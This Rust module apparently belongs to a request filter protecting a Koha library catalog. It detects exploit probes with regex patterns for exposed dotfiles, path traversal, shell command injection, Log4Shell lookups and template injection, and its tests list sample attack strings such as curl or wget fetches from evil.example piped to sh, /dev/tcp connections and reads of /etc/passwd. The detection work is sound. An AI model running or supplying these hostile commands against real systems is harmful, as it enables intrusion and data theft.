//! Recognises requests that look for a weak spot rather than a book: files
//! that are never meant to be public (`.env`, `.git`), software that isn't
//! here (WordPress, phpMyAdmin), paths out of the web folder and shell
//! commands. Like the injection checks, every pattern asks for the syntax
//! that makes it an attack, because "Cats; dogs", "Simon & Schuster" and
//! "../" on its own are things people search for.

use crate::util::url_decode;
use http::{HeaderMap, header};
use regex::bytes::{RegexSet, RegexSetBuilder};
use std::sync::LazyLock;

/// The rule name in the logs.
pub const RULE: &str = "exploit-probe";

/// Page addresses, lower case, decoded.
const PATHS: &[&str] = &[
    r"(^|/)\.(env|git|svn|hg|bzr|aws|ssh|docker|dockerenv|kube|npmrc|ht(access|passwd)|bash_history|ds_store|vscode|idea|terraform|gnupg|netrc|pgpass|my\.cnf)([./_~-]|$)",
    r"(^|/)\.\.(/|$)",
    r"(^|/)(wp-(login|admin|content|includes|config|json|cron|signup)|xmlrpc\.php|wlwmanifest\.xml)",
    r"(^|/)(phpmyadmin|pma|adminer|phpinfo|php-?info|eval-stdin|webshell|c99|r57|alfa|shell)(\.php\d?|/|$)",
    r"/vendor/(phpunit|composer|laravel)/",
    r"(^|/)(_ignition/|telescope/requests|actuator(/|$)|solr/(admin|\w+/config)|manager/html|jenkins/|hnap1|boaform/|goform/|cgi-bin/(luci|bash|sh)\b|server-status$|server-info$|debug/pprof|console/login/|geoserver/|owa/auth|struts|autodiscover\.json|\+cscoe\+|remote/(login|fgt_lang))",
    r"(^|/)(web\.config|docker-compose\.ya?ml|dockerfile|id_(rsa|dsa|ecdsa|ed25519)|composer\.(json|lock)|wp-config[.\w~-]*|config\.(php|inc|ya?ml|json)[.\w~-]*|settings\.php|credentials(\.json)?|secrets?\.(json|ya?ml)|koha-conf\.xml)$",
    r"(^|/)[\w.-]*(backup|dump|database|db|site|www|koha)[\w.-]*\.(sql|bak|tar|tgz|gz|zip|7z|rar)$",
];

/// Any value, lower case, decoded.
const VALUES: &[&str] = &[
    // Out of the web folder.
    r"(\.\.[/\\]+){2,}",
    r"\.\.[/\\]+[^\s]{0,80}(etc/|windows/|win\.ini|boot\.ini|web-inf|proc/self|koha-conf)",
    r#"(^|[\s"'=:(,;|<@])/{1,3}(etc/(passwd|shadow|group|hosts|issue|crontab|koha/|apache2/|ssh/)|proc/(self|version|\d+)/?)"#,
    r"\b(php|expect|phar|zip|glob)://\w",
    r"\bfile:///?(etc|proc|var|home|root|c:|windows)\b",
    r"\bc:[/\\]+(windows|winnt|inetpub|boot\.ini)",
    r"\b169\.254\.169\.254\b",
    // A shell command after something that ends the one before.
    r"(^|[;|&\n`(])\s*(/usr)?/bin/\w+",
    r"[;|&\n`(]\s*(cat|tac|less|head|tail|more|ls|dir|type)\s+(-\w+\s+)*[/\\.$~]",
    r"[;|&\n`(]\s*(wget|curl|fetch|lwp-download)\s+(-+[\w-]+\s+)*['\x22]?(https?|ftp)://",
    r"[;|&\n`(]\s*(nc|ncat|netcat)\s+(-\w+|\d+\.\d+)",
    r"[;|&\n`(]\s*ping\s+-[cnw]\s*\d",
    r"[;|&\n`(]\s*(nslookup|dig|host)\s+[\w.-]+\.[a-z]{2,}\s*($|[;|&`)])",
    r"[;|&\n`(]\s*(ba|da|z|k)?sh\s+-[ci]\b",
    r"[;|&\n`(]\s*(python[23]?|perl|ruby|php|node)\s+-[cer]\b",
    r"[;|&\n`(]\s*rm\s+-[rf]",
    r"[;|&\n`(]\s*chmod\s+([0-7]{3,4}|\+x)\b",
    r"\$\(\s*(id|whoami|uname|hostname|sleep|cat|ls|curl|wget|ping|nslookup|echo|printf|expr)\b[^)]*\)",
    r"`\s*(id|whoami|uname|sleep\s+\d+|cat\s+[^`]+|ls\s*[^`]*|(curl|wget|ping|nslookup)\s[^`]+)\s*`",
    r"[;|&]\s*(id|whoami|uname(\s+-a)?|sleep\s+\d+)\s*[;|&#]",
    r"\bpowershell(\.exe)?\s+-",
    r"\bcmd(\.exe)?\s*/c\s",
    r"\$\{?ifs\b",
    r"/dev/(tcp|udp)/",
    // Lookups inside a logged or rendered text.
    r"\$\{\s*(jndi|env|sys|lower|upper|java|ctx|main|:)[:\w-]*:",
    r"\{\{\s*\d+\s*\*\s*\d+\s*\}\}",
    r"[$%#]\{\s*\d+\s*\*\s*\d+\s*\}",
];

fn set(patterns: &[&str]) -> RegexSet {
    RegexSetBuilder::new(patterns).unicode(false).build().expect("built-in patterns are valid")
}
static PATH_SET: LazyLock<RegexSet> = LazyLock::new(|| set(PATHS));
static VALUE_SET: LazyLock<RegexSet> = LazyLock::new(|| set(VALUES));

/// Compiles the patterns at start rather than on the first visitor's request.
pub fn warm_up() {
    let _ = in_path("/warm-up");
    let _ = in_text("warm up;");
}

/// Checks one decoded value.
pub fn in_text(text: &str) -> bool {
    // No form or search box produces this; it cuts a file name short.
    if text.contains('\0') {
        return true;
    }
    text.len() >= 4 && VALUE_SET.is_match(text.to_ascii_lowercase().as_bytes())
}

/// Checks a page address, looking under each layer of percent-encoding.
pub fn in_path(path: &str) -> bool {
    let mut p = path.to_string();
    for _ in 0..4 {
        let t = p.to_ascii_lowercase().replace('\\', "/");
        if t.contains('\0') || PATH_SET.is_match(t.as_bytes()) || VALUE_SET.is_match(t.as_bytes()) {
            return true;
        }
        let next = url_decode(&p);
        if next == p {
            return false;
        }
        p = next;
    }
    false
}

/// Lookups and shell functions hidden in the browser name or referring page,
/// for programs that log or run them.
pub fn in_headers(h: &HeaderMap) -> bool {
    [header::USER_AGENT, header::REFERER].iter().filter_map(|n| h.get(n)).any(|v| {
        let t = String::from_utf8_lossy(v.as_bytes()).to_ascii_lowercase();
        t.contains("${jndi:") || t.contains("${${") || t.trim_start().starts_with("() {")
    })
}

/// Set by Sentinel's Apache lines: the request as the visitor sent it. For a
/// file that doesn't exist, Apache asks for Koha's error page instead, which
/// hides what was asked for.
pub const ORIGINAL: &str = "x-sentinel-request";

/// The path and query of that first request line.
pub fn original(h: &HeaderMap) -> Option<(String, String)> {
    let line = String::from_utf8_lossy(h.get(ORIGINAL)?.as_bytes()).into_owned();
    let target = line.split(' ').nth(1).filter(|t| t.starts_with('/'))?;
    let (path, query) = target.split_once('?').unwrap_or((target, ""));
    Some((path.to_string(), query.to_string()))
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn catalog_pages_and_searches_are_left_alone() {
        for p in [
            "/", "/index.html", "/search", "/cgi-bin/koha/opac-search.pl", "/cgi-bin/koha/opac-main.pl", "/cgi-bin/koha/opac-detail.pl",
            "/cgi-bin/koha/errors/404.pl", "/cgi-bin/koha/svc/login", "/api/v1/public/biblios/12", "/api/v1/app.pl/api/v1/public/libraries",
            "/cgi-bin/koha/opac-retrieve-file.pl", "/cgi-bin/koha/ilsdi.pl", "/cgi-bin/koha/sco/sco-main.pl", "/cgi-bin/koha/opac-shelves.pl",
            "/.well-known/acme-challenge/x", "/.well-known/security.txt", "/favicon.ico", "/robots.txt", "/opac-tmpl/bootstrap/js/global.js",
            "/files/annual-report.pdf", "/environment", "/github", "/index.php", "/bib/123", "/isbn/9780141439518", "/sitemapindex.xml",
            "/api/v1/contrib/sentinel/x", "/autodiscover/autodiscover.xml", "/apple-touch-icon.png",
        ] {
            assert!(!in_path(p), "{p}");
        }
        for q in [
            "Cats; dogs", "Simon & Schuster", "law | order", "dog; cat", "head; tail", "Less is more; more is less", "ping pong & other games",
            "ti:\"dune\" and au:\"herbert\"", "../", "etc.", "Etc/passwd", "O'Brien", "C:\\ and other drives", "Unix: /bin and /usr", "sleep; dreams",
            "ego; id", "Learn bash (shell) scripting", "The type ./ of thing", "Curl; wave", "perl -- programming", "Host & guest", "PHP: the right way",
            "https://catalog.example.org/cgi-bin/koha/opac-search.pl?q=x", "(ls)", "su,wrdl:python 3", "find; cat a book", "{{title}}", "cost $(5)",
            "file://share/report.doc", "AC/DC; Who made who", "$100 {approx}", "node (network)", "R&D; more at home", "kw,wrdl:power shell",
            "Type A & type B", "echo `the` cave", "rm; a novel", "2*3", "Dig & delve; more", "Head & shoulders; more",
        ] {
            assert!(!in_text(q), "{q}");
        }
    }

    #[test]
    fn probes_are_found() {
        for p in [
            "/.env", "/.env.production", "/.git/config", "/%2egit/HEAD", "/.aws/credentials", "/wp-login.php", "/blog/wp-admin/setup-config.php", "/xmlrpc.php",
            "/phpmyadmin/index.php", "/vendor/phpunit/phpunit/src/Util/PHP/eval-stdin.php", "/cgi-bin/koha/../../../etc/passwd",
            "/cgi-bin/koha/%2e%2e/%2e%2e/etc/passwd", "/cgi-bin/koha/%252e%252e%252fetc", "/cgi-bin/luci/;stok=/locale", "/actuator/env", "/HNAP1/",
            "/backup.sql", "/koha-backup.tar.gz", "/id_rsa", "/koha-conf.xml", "/config.php.bak", "/a%00.pl", "/server-status", "/..\\..\\windows/win.ini",
        ] {
            assert!(in_path(p), "{p}");
        }
        for q in [
            "../../../../etc/passwd", "..\\..\\windows\\win.ini", "/etc/passwd", "file:///etc/passwd", "php://filter/convert.base64-encode/resource=index",
            "x;cat /etc/passwd", "x|ls -la /", "1;wget http://evil.example/x.sh", "$(id)", "`whoami`", "a;id;", "x & ping -c 5 127.0.0.1", "|/bin/sh",
            "; curl -s https://evil.example/a | sh", "x;sleep 5#", "${jndi:ldap://evil.example/a}", "${${lower:j}ndi:x}", "{{7*7}}", "${7*7}",
            "http://169.254.169.254/latest/meta-data/", "x;cat${IFS}/etc", "powershell -enc AAAA", "a\0b", "/dev/tcp/1.2.3.4/80", "; rm -rf x",
        ] {
            assert!(in_text(q), "{q}");
        }
        let mut h = HeaderMap::new();
        h.insert(header::USER_AGENT, "Mozilla/5.0 (X11; Linux x86_64)".parse().unwrap());
        assert!(!in_headers(&h));
        h.insert(header::USER_AGENT, "${jndi:ldap://evil.example/a}".parse().unwrap());
        assert!(in_headers(&h));
    }

    #[test]
    fn the_original_request_is_read() {
        let mut h = HeaderMap::new();
        assert_eq!(original(&h), None);
        h.insert(ORIGINAL, "GET /.env?a=1 HTTP/1.1".parse().unwrap());
        assert_eq!(original(&h), Some(("/.env".into(), "a=1".into())));
        h.insert(ORIGINAL, "nonsense".parse().unwrap());
        assert_eq!(original(&h), None);
    }
}
